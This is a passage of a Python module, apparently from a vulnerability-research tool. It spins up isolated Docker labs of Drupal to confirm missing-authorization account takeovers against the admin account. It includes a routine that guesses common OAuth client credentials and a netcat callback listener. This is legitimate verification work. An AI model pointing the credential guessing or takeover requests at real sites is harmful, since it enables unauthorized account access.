"""Dynamic verifier: el equivalente a wpverify.py pero para Drupal. Mismo contrato y mismo nivel
de exigencia (ver wpverify.py para la filosofia completa: nada se marca `verified` por un 200/302,
solo por una prueba real) -- este modulo es DELIBERADAMENTE una copia estructural, no una
abstraccion compartida: WordPress y Drupal difieren lo bastante (wp-cli vs Drush, add_action()/
wp_ajax vs *.routing.yml, wp-login.php vs el formulario con form_build_id de /user/login) que
intentar una base comun demasiado pronto arriesgaria romper el verificador de WordPress, ya
probado en produccion por el analista. Si el patron se repite para un tercer CMS, se extrae
entonces una base comun.

Primer paso ("poco a poco"): SOLO cubre missing-authorization/idor (account-takeover), el mismo
caso con el que empezo el soporte de WordPress. Las demas clases (path-traversal, sqli, xss...)
se añaden despues siguiendo el mismo patron que ya se aplico en wpverify.py.

Diferencia de arquitectura clave frente a WordPress: la imagen oficial `drupal:10-apache` NO trae
Drush, as que esto construye (una vez, cacheado) una imagen derivada con Drush instalado via
Composer -- ver drupal_lab/Dockerfile. Y como esa imagen YA tiene Drush instalado EN EL MISMO
contenedor que sirve Apache, no hace falta un volumen compartido ni un contenedor efimero
separado para las operaciones de "wp-cli" (a diferencia de WordPress, que necesita wordpress:cli
como imagen aparte): los comandos de Drush y la copia del modulo van directos por `docker exec`
contra el propio contenedor que esta vivo, igual que write_canary() ya hace en wpverify.py.

Requiere un Docker DAEMON alcanzable (mismo chequeo honesto que wpverify.py) y, la PRIMERA vez,
internet para construir la imagen de Drush (coste unico, cacheado despues)."""
from __future__ import annotations

import io
import os
import re
import secrets
import subprocess
import tarfile
import time
from dataclasses import dataclass, field
from typing import Callable, List, Optional

from .wpverify import (WpVerifyResult, _docker_daemon_ok, _http_request, _lab_host, _pick_param,
                       _redirect_location_is_external, _screenshot_response, _token,
                       _XssBrowserSession, _ID_HINTS, _EMAIL_HINTS, _PASS_HINTS, _PATH_HINTS,
                       _CMD_HINTS, _SQLI_HINTS, _URL_HINTS, _XSS_HINTS, _XML_HINTS,
                       _REDIRECT_HINTS, _FILE_UPLOAD_HINTS)
from .payload_kb import load_xss_payloads

_MYSQL_IMAGE = "mysql:5.7"
# PostgreSQL backend: some real Drupal CVEs only exist in the PostgreSQL-specific query path
# (e.g. CVE-2026-9082, Drupal core SQLi -- "a specially crafted request can trigger arbitrary
# SQL injection on sites using PostgreSQL"). Against MySQL that vulnerable code path is never
# reached at all, so verification can never succeed no matter how good the payload is --
# confirmed existing as a known, documented gap (see verify_drupal_sqli's own docstring) before
# this was added. drupal:10-apache already ships pdo_pgsql (confirmed: `php -m` lists it), so no
# custom image build is needed for the Drupal side -- only a postgres container to talk to.
_POSTGRES_IMAGE = "postgres:16-alpine"
_DRUPAL_DRUSH_IMAGE = "binoracle-drupal-drush:10"
_DRUPAL_DOCKERFILE_DIR = os.path.join(os.path.dirname(__file__), "drupal_lab")


def _add_shot(boot, url: str, method: str, status: int, body: str,
              caption_es: str, caption_en: str = "", highlight: str = "") -> None:
    """Captura HTTP screenshot y lo añade a boot.shots si Playwright tiene exito."""
    png = _screenshot_response(url, method, status, (body or "")[:2000], highlight=highlight)
    if png:
        boot.shots.append({"png_b64": png, "caption_es": caption_es,
                           "caption_en": caption_en or caption_es, "url": url})


def _run(cmd: List[str], timeout: float = 60.0, input_text=None) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, input=input_text)


def _image_exists(tag: str, timeout: float = 10.0) -> bool:
    try:
        r = _run(["docker", "image", "inspect", tag], timeout=timeout)
        return r.returncode == 0
    except Exception:
        return False


class _Lab:
    """Recursos Docker efimeros de una verificacion de Drupal (red + 2 contenedores). Sin volumen
    compartido -- ver docstring del modulo. Nunca deja nada vivo, tampoco si algo falla a mitad."""

    def __init__(self, tag: str):
        self.tag = tag
        self.net = f"binoracle-drupalverify-{tag}"
        self.mysql = f"binoracle-drupalverify-{tag}-db"
        self.postgres = f"binoracle-drupalverify-{tag}-pgdb"
        self.drupal = f"binoracle-drupalverify-{tag}-cms"
        self._created: List[tuple] = []
        self._last_run_error = ""   # stderr/stdout real del ultimo "docker run" fallido

    def sh(self, *args, timeout=60.0, input_text=None):
        # Bug real (mismo patron que genericverify.py/_GenericLab.sh): _run() es un
        # subprocess.run() crudo -- un build/exec colgado (TimeoutExpired) o el daemon Docker
        # cayendo a mitad de verificacion (OSError) se propagaba sin capturar hasta
        # investigate_cve(), perdiendo la investigacion ENTERA (incluidos hallazgos ya
        # confirmados por el LLM), no solo la verificacion dinamica.
        try:
            return _run(["docker"] + list(args), timeout=timeout, input_text=input_text)
        except subprocess.TimeoutExpired as e:
            return subprocess.CompletedProcess(
                args=["docker"] + list(args), returncode=124,
                stdout=(e.stdout or "") if isinstance(e.stdout, str) else "",
                stderr=f"docker {' '.join(args)} timed out after {timeout}s")
        except OSError as e:
            return subprocess.CompletedProcess(
                args=["docker"] + list(args), returncode=127,
                stdout="", stderr=f"docker binary unavailable or exec failed: {e}")

    def ensure_drush_image(self, step, timeout: float = 600.0) -> bool:
        """Construye la imagen derivada con Drush SOLO si no esta ya cacheada -- coste de red
        unico, igual que un `docker pull` la primera vez (ver modulo docstring)."""
        if _image_exists(_DRUPAL_DRUSH_IMAGE):
            step(f"imagen '{_DRUPAL_DRUSH_IMAGE}' ya cacheada, no hace falta construirla de nuevo.")
            return True
        step(f"construyendo '{_DRUPAL_DRUSH_IMAGE}' (drupal:10-apache + Drush via Composer) -- "
             f"solo la primera vez, necesita internet; quedara cacheada para las siguientes...")
        # --platform linux/amd64 here MUST match the --platform start_drupal() uses to run
        # this exact tag. Without it, `docker build` defaults to the host's native arch (arm64
        # on Apple Silicon); a locally-built, single-platform arm64 image is invisible to a
        # later `docker run --platform linux/amd64 <same tag>` (Docker doesn't emulate a local
        # image under a mismatched platform -- it looks for a registry to pull from instead,
        # and fails with "pull access denied" since this tag was never pushed anywhere).
        # Confirmed live: this broke every Drupal verification the very first time this image
        # needed building from scratch on a fresh machine/cache -- any run before that worked
        # only because an old image (built some other way) happened to already be amd64.
        r = self.sh("build", "--platform", "linux/amd64", "-t", _DRUPAL_DRUSH_IMAGE,
                   _DRUPAL_DOCKERFILE_DIR, timeout=timeout)
        if r.returncode != 0:
            step(f"fallo construyendo la imagen de Drush: {(r.stderr or r.stdout or '')[-800:]}")
            return False
        return True

    def setup_network(self):
        _net_err = ""
        for _attempt in range(3):
            r = self.sh("network", "create", self.net, timeout=30)
            if r.returncode == 0:
                break
            _net_err = r.stderr.strip()[:200]
            if _attempt < 2:
                time.sleep(3)
        else:
            raise RuntimeError(f"docker network create failed: {_net_err}")
        self._created.append(("network", self.net))

    def start_mysql(self, root_pw: str, db_pw: str) -> bool:
        # "docker run" puede fallar de entrada (429 de Docker Hub, disco lleno, conflicto de
        # nombre...) sin que el contenedor llegue a existir -- sin esta comprobacion el fallo
        # quedaba enmascarado y mysql_ready() agotaba su timeout completo (~7.5 min) para acabar
        # reportando el generico "MySQL no respondio a tiempo" (mismo bug que start_mysql en
        # wpverify.py, corregido con el mismo patron).
        r = self.sh("run", "-d", "--name", self.mysql, "--network", self.net, "--platform", "linux/amd64",
               "-e", f"MYSQL_ROOT_PASSWORD={root_pw}", "-e", "MYSQL_DATABASE=drupal",
               "-e", "MYSQL_USER=drupal", "-e", f"MYSQL_PASSWORD={db_pw}", _MYSQL_IMAGE,
               timeout=90)
        if r.returncode != 0:
            self._last_run_error = (r.stderr or r.stdout or "").strip()[:300]
            return False
        self._created.append(("container", self.mysql))
        return True

    def mysql_ready(self, db_pw: str, tries: int = 150, delay: float = 3.0) -> bool:
        # mismo margen generoso que wpverify.py: InnoDB bajo emulacion (Apple Silicon) puede
        # tardar varios minutos en el primer arranque.
        for _ in range(tries):
            r = self.sh("exec", self.mysql, "mysqladmin", "ping", "-udrupal",
                       f"-p{db_pw}", "-h", "127.0.0.1", timeout=10)
            if r.returncode == 0:
                return True
            time.sleep(delay)
        return False

    def start_postgres(self, db_pw: str) -> bool:
        # mismo fallo-silencioso que start_mysql (ver su comentario) -- aqui tambien se comprueba
        # el returncode del "docker run" antes de dar el contenedor por creado.
        r = self.sh("run", "-d", "--name", self.postgres, "--network", self.net,
               "--platform", "linux/amd64",
               "-e", "POSTGRES_DB=drupal", "-e", "POSTGRES_USER=drupal",
               "-e", f"POSTGRES_PASSWORD={db_pw}", _POSTGRES_IMAGE,
               timeout=90)
        if r.returncode != 0:
            self._last_run_error = (r.stderr or r.stdout or "").strip()[:300]
            return False
        self._created.append(("container", self.postgres))
        return True

    def postgres_ready(self, tries: int = 150, delay: float = 3.0) -> bool:
        for _ in range(tries):
            r = self.sh("exec", self.postgres, "pg_isready", "-U", "drupal", timeout=10)
            if r.returncode == 0:
                return True
            time.sleep(delay)
        return False

    def start_drupal(self) -> Optional[str]:
        """Publica el puerto 80 en un puerto aleatorio de 0.0.0.0 -- mismo razonamiento de
        Docker-fuera-de-Docker que start_wordpress() en wpverify.py (ver _lab_host())."""
        self.sh("run", "-d", "--name", self.drupal, "--network", self.net, "--platform", "linux/amd64",
               "-p", "0.0.0.0::80", _DRUPAL_DRUSH_IMAGE, timeout=90)
        self._created.append(("container", self.drupal))
        r = self.sh("port", self.drupal, "80", timeout=15)
        m = re.search(r":(\d+)\s*$", (r.stdout or "").strip())
        return m.group(1) if m else None

    def http_ready(self, port: str, tries: int = 150, delay: float = 3.0) -> bool:
        # BUG FOUND LIVE (2026-12-02): this checked `r.status_code`, which does not exist on
        # the response object urllib.request.urlopen() returns (it's `.status`, like
        # http.client.HTTPResponse -- `.status_code` is a requests-library-ism). That
        # AttributeError was silently swallowed by the bare `except Exception: pass` below, so
        # this ALWAYS returned False after exhausting every retry, no matter how healthy the
        # real server was -- confirmed live: the container's own access log showed consistent
        # "GET /user/login HTTP/1.1" 302 (a perfectly healthy response) on every single poll,
        # while this function kept reporting "not ready" the entire time. Drupal's own 302
        # redirect away from /user/login (to the installer, or to the dashboard once logged in)
        # also means a plain urlopen() would raise urllib.error.HTTPError for some redirect
        # targets depending on scheme/host handling -- caught explicitly below so a redirect
        # itself counts as "the server is alive and answering", not a failure.
        import urllib.request
        import urllib.error
        url = f"http://{_lab_host()}:{port}/user/login"
        for _ in range(tries):
            try:
                with urllib.request.urlopen(url, timeout=5) as r:
                    if r.status < 500:
                        return True
            except urllib.error.HTTPError as e:
                if e.code < 500:
                    return True
            except Exception:
                pass
            time.sleep(delay)
        return False

    def logs_tail(self, name: str, lines: int = 40) -> str:
        try:
            r = self.sh("logs", "--tail", str(lines), name, timeout=15)
            return ((r.stdout or "") + (r.stderr or "")).strip()
        except Exception as e:
            return f"(no se pudieron leer logs de {name}: {e})"

    def drush(self, *args, timeout: float = 120.0) -> subprocess.CompletedProcess:
        """Drush ya vive EN el propio contenedor Apache (imagen derivada, ver modulo docstring) --
        un simple `docker exec`, sin contenedor aparte ni volumen compartido."""
        return self.sh("exec", "-w", "/opt/drupal", self.drupal, "vendor/bin/drush", *args,
                       timeout=timeout)

    def write_canary(self, path: str, content: str, timeout: float = 15.0) -> bool:
        r = self.sh("exec", "-i", self.drupal, "sh", "-c", f"cat > {path}",
                    input_text=content, timeout=timeout)
        return r.returncode == 0

    def start_listener(self, timeout: float = 30.0) -> Optional[str]:
        """Igual que start_listener() en wpverify.py: un contenedor 'callback' en la MISMA red
        del laboratorio, para confirmar SSRF por una conexion saliente real registrada con un
        token unico."""
        self.listener = f"binoracle-drupalverify-{self.tag}-ssrf"
        r = self.sh("run", "-d", "--name", self.listener, "--network", self.net, "alpine:3.20",
                   "sh", "-c", "while true; do nc -l -p 8080 >> /var/log/ssrf.log 2>&1; done",
                   timeout=timeout)
        if r.returncode != 0:
            return None
        self._created.append(("container", self.listener))
        return self.listener

    def listener_log(self, timeout: float = 10.0) -> str:
        r = self.sh("exec", self.listener, "cat", "/var/log/ssrf.log", timeout=timeout)
        return (r.stdout or "") if r.returncode == 0 else ""

    def container_ip(self, name: str, timeout: float = 10.0) -> Optional[str]:
        r = self.sh("inspect", "-f",
                   f"{{{{(index .NetworkSettings.Networks \"{self.net}\").IPAddress}}}}",
                   name, timeout=timeout)
        ip = (r.stdout or "").strip()
        return ip or None

    def find_in_webroot(self, token: str, timeout: float = 10.0) -> Optional[str]:
        """Analogo a find_in_webroot() en wpverify.py pero para la carpeta de ficheros publicos
        de Drupal (sites/default/files, el destino de 'public://' -- el stream wrapper que
        practicamente todo formulario de subida de Drupal usa por defecto)."""
        r = self.sh("exec", self.drupal, "sh", "-c",
                   f"find /opt/drupal/web/sites/default/files -iname '*{token}*' -type f "
                   f"2>/dev/null | head -1", timeout=timeout)
        p = (r.stdout or "").strip()
        return p or None

    def install_module(self, host_module_dir: str, slug: str, timeout: float = 60.0) -> bool:
        """Empaqueta el modulo (ya descargado en `host_module_dir`, que contiene <slug>/...) en un
        tar EN MEMORIA y lo pasa por stdin directamente a `docker exec -i` del contenedor Drupal
        YA vivo -- a diferencia de install_plugin() en wpverify.py, no hace falta un contenedor
        Alpine aparte ni un volumen con nombre, porque aqui no hay un segundo contenedor que
        necesite ver el mismo filesystem (Drush corre dentro del propio contenedor Apache)."""
        module_path = os.path.join(host_module_dir, slug)
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w") as tf:
            tf.add(module_path, arcname=slug)
        try:
            # input_text de self.sh/_run espera texto; el tar es binario, asi que se llama a
            # subprocess.run directamente (mismo patron que install_plugin() en wpverify.py).
            r = subprocess.run(
                ["docker", "exec", "-i", self.drupal, "sh", "-c",
                 "mkdir -p /opt/drupal/web/modules/custom && "
                 "tar -xf - -C /opt/drupal/web/modules/custom"],
                input=buf.getvalue(), capture_output=True, timeout=timeout)
        except subprocess.TimeoutExpired:
            return False
        return r.returncode == 0

    def teardown(self):
        for kind, name in reversed(self._created):
            try:
                if kind == "container":
                    self.sh("rm", "-f", name, timeout=30)
                elif kind == "network":
                    self.sh("network", "rm", name, timeout=15)
            except Exception:
                pass


def _drupal_login(base_url: str, user: str, password: str, timeout: float = 15.0):
    """Login real por el FORMULARIO de /user/login (no un shortcut de Drush): Drupal exige un
    `form_build_id` valido, obtenido de un GET previo a la misma pagina -- sin el, el POST se
    rechaza silenciosamente. Devuelve una sesion logueada (requests.Session) con la cookie
    SESS*/SSESS* presente, o None si el login fallo.

    requests.Session() DIRECTAMENTE, nunca _make_session() -- este login es parte del
    laboratorio efimero, que nunca debe ir por Burp aunque este configurado (ver _lab_host() en
    wpverify.py)."""
    import requests
    s = requests.Session()
    try:
        r0 = s.get(f"{base_url}/user/login", timeout=timeout)
        m = re.search(r'name="form_build_id"\s+value="([^"]+)"', r0.text or "")
        form_build_id = m.group(1) if m else ""
        s.post(f"{base_url}/user/login", data={
            "name": user, "pass": password, "form_id": "user_login_form",
            "form_build_id": form_build_id, "op": "Log in",
        }, timeout=timeout, allow_redirects=True)
    except Exception:
        return None
    logged_in = any(c.name.startswith(("SESS", "SSESS")) for c in s.cookies)
    return s if logged_in else None


def _try_drupal_oauth(base_url: str, step: Callable) -> Optional[str]:
    """Try Drupal Simple OAuth module: POST /oauth/token with common client credentials.

    Returns 'Bearer <access_token>' or None. Only relevant when the target has the
    Simple OAuth / OAuth2 contrib module installed (common on API-first Drupal sites).

    SOLO client_credentials grant. Habia tambien un intento de "password grant" con la cuenta
    admin del laboratorio (scope=administrator) que se elimino por dos razones (encontrado en
    revision 2026-12-02, nunca llego a ejecutarse de verdad en ningun test):
      1) Estaba roto de forma estructural -- el body nunca incluia el parametro `password=` (ni
         la funcion recibia `admin_pass` como argumento), asi que cualquier servidor OAuth2 real
         lo habria rechazado siempre con 400 invalid_request. Nunca pudo devolver un token.
      2) Aunque hubiera funcionado, el token resultante habria estado scopeado como
         ADMINISTRADOR -- aplicarlo despues a la sesion del atacante de BAJO PRIVILEGIO
         (sub_sess, ver _bootstrap_drupal_lab) habria corrompido toda la prueba de account-
         takeover: el "atacante" ya seria admin por la cabecera Bearer, sin importar si el
         endpoint objetivo es realmente vulnerable -- un falso positivo sistemico esperando a
         que el bug (1) se arreglase sin arreglar tambien esto.
    El bearer de client_credentials SI es seguro de reusar (no esta ligado a ningun usuario ni
    privilegio especifico, solo a un cliente OAuth generico) -- ver donde se consume en
    _bootstrap_drupal_lab.
    """
    import json as _j
    _common_client_ids = ["drupal", "default", "api_client", "oauth2_client", "rest_api"]
    _common_secrets = ["drupal", "secret", "password", "default", ""]
    _token_endpoints = ["/oauth/token", "/oauth2/token"]

    for ep in _token_endpoints:
        url = base_url.rstrip("/") + ep
        for cid in _common_client_ids:
            for csecret in _common_secrets:
                try:
                    body = (f"grant_type=client_credentials"
                            f"&client_id={cid}&client_secret={csecret}")
                    r = _http_request("POST", url, data=body,
                                      headers={"Content-Type": "application/x-www-form-urlencoded"},
                                      timeout=8)
                    if r.status_code == 200:
                        data = _j.loads(r.text or "{}")
                        t = data.get("access_token") or ""
                        if t:
                            step(f"  drupalverify: OAuth2 Bearer token (client_credentials, {cid})")
                            return f"Bearer {t}"
                except Exception:
                    continue
    return None


def _substitute_path_param(endpoint: str, param_name: str, value: str) -> "tuple[str, bool]":
    """Si `{param_name}` aparece LITERAL dentro de `endpoint` (la convencion de ruta de Symfony/
    Drupal, p.ej. '/mymodule/update/{uid}'), lo sustituye por `value` y devuelve
    (endpoint_sustituido, True) -- esto es lo que hace falta cuando el ID objetivo viene
    enlazado como ARGUMENTO del metodo del controlador por el propio enrutador, no como un
    parametro de query/body que el codigo lea con $request->get(). Si el placeholder no aparece
    en el endpoint, lo devuelve sin tocar y (endpoint, False): el caller entonces sabe que debe
    mandar `param_name` como parametro normal, igual que antes."""
    if not param_name:
        return endpoint, False
    token = "{" + param_name + "}"
    if token in endpoint:
        return endpoint.replace(token, value), True
    return endpoint, False


def _check_prereqs(module_source_dir: str, slug: str) -> Optional[WpVerifyResult]:
    res = WpVerifyResult()
    if not _docker_daemon_ok():
        res.available = False
        res.detail = "sin daemon Docker alcanzable (o sin CLI de docker instalado)"
        res.limitations.append("verificacion dinamica NO intentada: revisa que Docker Desktop/"
                               "dockerd este arrancado y, si binoracle corre dentro de Docker, "
                               "que el socket del host este montado en docker-compose.yml")
        return res
    if not os.path.isdir(os.path.join(module_source_dir, slug)):
        res.detail = f"no se encuentra {slug}/ dentro de {module_source_dir}"
        res.limitations.append("el codigo del modulo no tiene la forma esperada (<slug>/...)")
        return res
    return None


@dataclass
class _DrupalLabSession:
    lab: "_Lab"
    base_url: str
    admin_user: str
    admin_pass: str
    sub_user: str
    sub_pass: str
    sub_sess: object
    admin_sess: object
    shots: list = field(default_factory=list)
    oauth_bearer: Optional[str] = None  # Set if Simple OAuth module is active


def _bootstrap_drupal_lab(lab: "_Lab", module_source_dir: str, slug: str, step,
                          res: WpVerifyResult, t0: float,
                          budget_s: float,
                          db_backend: str = "mysql") -> Optional[_DrupalLabSession]:
    """Pasos 1-4 compartidos, analogos a _bootstrap_lab() en wpverify.py: Drupal instalado, modulo
    activo (o sitio core desnudo -- ver `slug`), usuario de bajo privilegio creado y logueado.
    Devuelve None si algo falla, con `res` ya relleno.

    `slug`: slug del modulo contrib a copiar/activar, o CADENA VACIA para el modo CORE-ONLY --
    CVEs de Drupal core puro (p.ej. CVE-2026-9082/SA-CORE-2026-004) donde no hay ningun
    `<slug>/` que empaquetar porque el codigo vulnerable vive en core/..., no en
    modules/custom/. Con `slug=""` se salta tanto `lab.install_module()` como
    `drush pm:enable`, y el sitio recien instalado por `drush site:install` se usa
    directamente como objetivo -- antes de soportar este modo, `slug=""` empaquetaba el
    checkout COMPLETO de Drupal core dentro de `modules/custom/` (install_module hace
    `tar.add(os.path.join(module_source_dir, slug), arcname=slug)`, y con slug="" eso es
    el propio `module_source_dir` entero) y luego fallaba en `pm:enable ''` de todas formas,
    gastando tiempo/disco antes de un fallo garantizado.

    `db_backend`: "mysql" (por defecto) o "postgres". Algunos CVEs reales de Drupal solo existen
    en el camino de consulta especifico de PostgreSQL (p.ej. CVE-2026-9082) -- contra MySQL ese
    codigo vulnerable nunca se alcanza, asi que la verificacion nunca puede tener exito sin
    importar que tan bueno sea el payload."""
    root_pw, db_pw = secrets.token_urlsafe(16), secrets.token_urlsafe(16)
    admin_user, admin_pass = "binoracle_admin", secrets.token_urlsafe(12)
    sub_user, sub_pass = "binoracle_subscriber", secrets.token_urlsafe(12)
    _use_pg = (db_backend or "mysql").lower() in ("postgres", "postgresql", "pgsql")

    if not lab.ensure_drush_image(step):
        res.detail = "no se pudo construir/encontrar la imagen de Drupal+Drush"
        return None

    step(f"levantando laboratorio Drupal+{'PostgreSQL' if _use_pg else 'MySQL'} "
         f"aislado en Docker (red propia)...")
    lab.setup_network()
    if _use_pg:
        if not lab.start_postgres(db_pw):
            res.detail = f"PostgreSQL no se pudo arrancar: {lab._last_run_error}"
            return None
        if not lab.postgres_ready():
            res.detail = "PostgreSQL no respondio a tiempo"
            res.logs.append("docker logs (postgres):\n" + lab.logs_tail(lab.postgres))
            return None
        step("PostgreSQL listo; arrancando Drupal...")
    else:
        if not lab.start_mysql(root_pw, db_pw):
            res.detail = f"MySQL no se pudo arrancar: {lab._last_run_error}"
            return None
        if not lab.mysql_ready(db_pw):
            res.detail = "MySQL no respondio a tiempo"
            res.logs.append("docker logs (mysql):\n" + lab.logs_tail(lab.mysql))
            return None
        step("MySQL listo; arrancando Drupal...")
    port = lab.start_drupal()
    if not port:
        res.detail = "no se pudo publicar el puerto de Drupal"
        res.logs.append("docker logs (drupal):\n" + lab.logs_tail(lab.drupal))
        return None
    if not lab.http_ready(port):
        res.detail = "Drupal no respondio a tiempo"
        res.logs.append("docker logs (drupal):\n" + lab.logs_tail(lab.drupal))
        return None
    base_url = f"http://{_lab_host()}:{port}"
    step(f"Drupal listo en {base_url}; instalando el sitio via Drush (site:install)...")

    _db_url = (f"pgsql://drupal:{db_pw}@{lab.postgres}/drupal" if _use_pg
              else f"mysql://drupal:{db_pw}@{lab.mysql}/drupal")
    r = lab.drush("site:install", "standard",
                 f"--db-url={_db_url}",
                 f"--account-name={admin_user}", f"--account-pass={admin_pass}",
                 "--site-name=binoracle-lab", "-y", timeout=180)
    if r.returncode != 0:
        res.detail = f"drush site:install fallo: {(r.stderr or r.stdout or '')[:300]}"
        return None
    step("Drupal instalado (el admin creado por site:install es siempre uid=1, superusuario -- "
         "el mismo papel que juega el admin en el laboratorio de WordPress).")

    if slug:
        step(f"copiando el modulo ({slug}) al contenedor y activandolo...")
        if not lab.install_module(module_source_dir, slug):
            res.detail = "no se pudo copiar el modulo al laboratorio"
            return None
        r = lab.drush("pm:enable", slug, "-y", timeout=60)
        if r.returncode != 0:
            res.detail = f"activacion del modulo fallo: {(r.stderr or r.stdout or '')[:300]}"
            res.limitations.append("si el slug/version descargados no coinciden con el afectado, o "
                                   "el modulo trae dependencias no instaladas, pm:enable puede fallar")
            return None
        step("modulo activo. Creando el usuario de bajo privilegio...")
    else:
        # Modo CORE-ONLY: CVE de Drupal core puro (p.ej. CVE-2026-9082/SA-CORE-2026-004), sin
        # ningun modulo contrib que instalar/activar -- el sitio recien instalado por
        # `drush site:install` YA ES el objetivo completo, ya que el codigo vulnerable vive en
        # core/... (EntityQuery, Views, Form API, etc.), no en modules/custom/.
        #
        # Encontrado en vivo reinvestigando CVE-2026-9082: antes de este fix, con slug="" (el
        # caso real de Drupal core, donde no hay <slug>/ que empaquetar) se llamaba sin
        # condicion a install_module()/pm:enable('') -- install_module() hace
        # `tarfile.open(...).add(os.path.join(module_source_dir, ''), arcname='')`, es decir
        # empaquetaria el checkout COMPLETO de Drupal core (varios cientos de MB) dentro de
        # `modules/custom/` y luego `drush pm:enable ''` fallaria de todas formas (no hay
        # ningun modulo real llamado '') -- un fallo garantizado, mas tardio y mas caro
        # (tar/copy de todo el repo) que simplemente no intentarlo. Saltar ambos pasos cuando
        # no hay slug deja el sitio exactamente como `site:install` lo dejo, que es el estado
        # correcto para atacar codigo de core.
        step("CVE de Drupal CORE (sin modulo contrib que instalar) -- usando el sitio recien "
             "instalado directamente, sin copiar/activar ningun modulo custom...")

    r = lab.drush("user:create", sub_user, f"--mail={sub_user}@binoracle-lab.invalid",
                 f"--password={sub_pass}", timeout=30)
    if r.returncode != 0:
        res.detail = f"creacion del usuario de bajo privilegio fallo: {(r.stderr or r.stdout or '')[:300]}"
        return None

    if budget_s - (time.time() - t0) < 30:
        res.detail = "presupuesto de tiempo agotado antes de intentar el ataque"
        return None

    step(f"iniciando sesion como '{sub_user}' (bajo privilegio, via el formulario real de "
         f"/user/login)...")
    sub_sess = _drupal_login(base_url, sub_user, sub_pass)
    if sub_sess is None:
        res.detail = "no se pudo iniciar sesion como el usuario de bajo privilegio"
        return None
    res.logs.append(f"login subscriber: OK ({sub_user})")

    admin_sess = _drupal_login(base_url, admin_user, admin_pass)

    # Try Simple OAuth Bearer token as supplemental auth (non-fatal if absent). Fix (2026-12-02):
    # esto se calculaba y se guardaba en oauth_bearer, pero ningun verify_drupal_* lo leia jamas
    # -- las ~50 peticiones HTTP que cuesta probar cada combinacion de client_id/secret se tiraban
    # siempre a la basura. Ahora, si se obtiene un token, se añade como cabecera `Authorization`
    # por defecto a sub_sess (la sesion del atacante de bajo privilegio): como es un token
    # client_credentials (no ligado a ningun usuario/privilegio, ver docstring de
    # _try_drupal_oauth), es seguro de sumar sin alterar el significado de la prueba -- solo
    # ayuda quando el endpoint objetivo exige autenticacion OAuth ademas de o en vez de la cookie
    # de sesion (comun en sitios Drupal API-first con REST/JSON:API protegido por Simple OAuth).
    _oauth_bearer = _try_drupal_oauth(base_url, step)
    if _oauth_bearer:
        sub_sess.headers["Authorization"] = _oauth_bearer

    # ReproBench-inspired pre-patch ground-truth check (see prepatch_check.py), same
    # non-blocking checkpoint genericverify._bootstrap_generic_lab()/wpverify._bootstrap_lab()
    # already use: BEFORE handing this lab off for exploitation, confirm -- when cve_agent.py
    # already dropped a patch-diff sidecar next to module_source_dir for this CVE -- that the
    # diff's removed/vulnerable lines are actually present in the module source this lab was
    # built from (or in the Drupal container itself, as a fallback). Surfaced as evidence
    # only (not hard-blocked): a False here is a strong warning for confidence-aggregation to
    # weigh, not an automatic verified=False.
    from .prepatch_check import run_prepatch_check_and_log
    run_prepatch_check_and_log(res, module_source_dir, str(lab.drupal or ""), step)

    return _DrupalLabSession(lab=lab, base_url=base_url, admin_user=admin_user,
                             admin_pass=admin_pass, sub_user=sub_user, sub_pass=sub_pass,
                             sub_sess=sub_sess, admin_sess=admin_sess, shots=[],
                             oauth_bearer=_oauth_bearer)


def verify_drupal_account_takeover(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, id_param_hint: str = "", email_param_hint: str = "", pass_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Equivalente Drupal de verify_wordpress_account_takeover: un modulo donde un usuario
    autenticado de bajo privilegio puede cambiar el email/password de OTRO usuario (uid=1, el
    superusuario que `drush site:install` crea) porque el controlador confia en un uid del
    request en vez de comprobarlo contra la sesion real. `verified` SOLO pasa a True con un
    SEGUNDO login independiente, con la password que esta misma ejecucion fijo -- igual de
    exigente que el equivalente de WordPress, nunca por un 200/302."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    params = parameters
    id_p = id_param_hint or _pick_param(params, _ID_HINTS)
    email_p = email_param_hint or _pick_param(params, _EMAIL_HINTS)
    pass_p = pass_param_hint or _pick_param(params, _PASS_HINTS)
    if not (email_p or pass_p):
        res.detail = "no se identifico un parametro de email ni de password en la hipotesis"
        res.limitations.append("la verificacion de account-takeover necesita un parametro de "
                               "email o de password; afina 'parameters' en la hipotesis del LLM "
                               "o pasalos a mano")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        admin_uid = "1"   # drush site:install SIEMPRE crea el primer usuario como uid=1
        m = (http_method or "POST").upper()
        payload = dict(params) if isinstance(params, dict) else dict.fromkeys(params or [], "")
        path_substituted = False
        if id_p:
            endpoint, path_substituted = _substitute_path_param(endpoint, id_p, admin_uid)
            if path_substituted:
                step(f"'{id_p}' es un parametro de RUTA (viene de *.routing.yml, no de "
                     f"$request->get()) -- sustituido directamente en la URL: {endpoint}")
            else:
                payload[id_p] = admin_uid
        new_email = f"takeover-{_token()}@binoracle-lab.invalid" if email_p else None
        new_pass = secrets.token_urlsafe(10) if pass_p else None
        if email_p:
            payload[email_p] = new_email
        if pass_p:
            payload[pass_p] = new_pass

        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "admin_uid_objetivo": admin_uid, "payload_enviado": payload,
            "metodo": m, "endpoint": endpoint,
        })
        step(f"enviando la peticion -- sesion de '{boot.sub_user}' (bajo privilegio) contra "
             f"{m} {endpoint}, apuntando al uid={admin_uid}...")
        try:
            # Fix real encontrado por code-review (2026-12-04): el bearer OAuth
            # client_credentials que _bootstrap_drupal_lab puede adjuntar como header por
            # defecto de sub_sess (ver su comentario) se asumio seguro por no estar ligado a
            # ningun USUARIO -- pero SI puede estar ligado a un SCOPE elevado si el sitio real
            # configuro ese cliente OAuth con privilegios de servicio (un patron real de Simple
            # OAuth). Para ESTA prueba en particular, cuya premisa ENTERA es que la sesion
            # ataca con privilegio BAJO, un bearer asi contaminaria el resultado: el ataque
            # "funcionaria" por tener de hecho un token con privilegio real, no por la
            # vulnerabilidad de autorizacion que se esta verificando -- un falso positivo real,
            # no solo teorico. Se excluye explicitamente el header Authorization de ESTA
            # peticion en concreto (headers=None lo quita para esta llamada sin tocar el resto
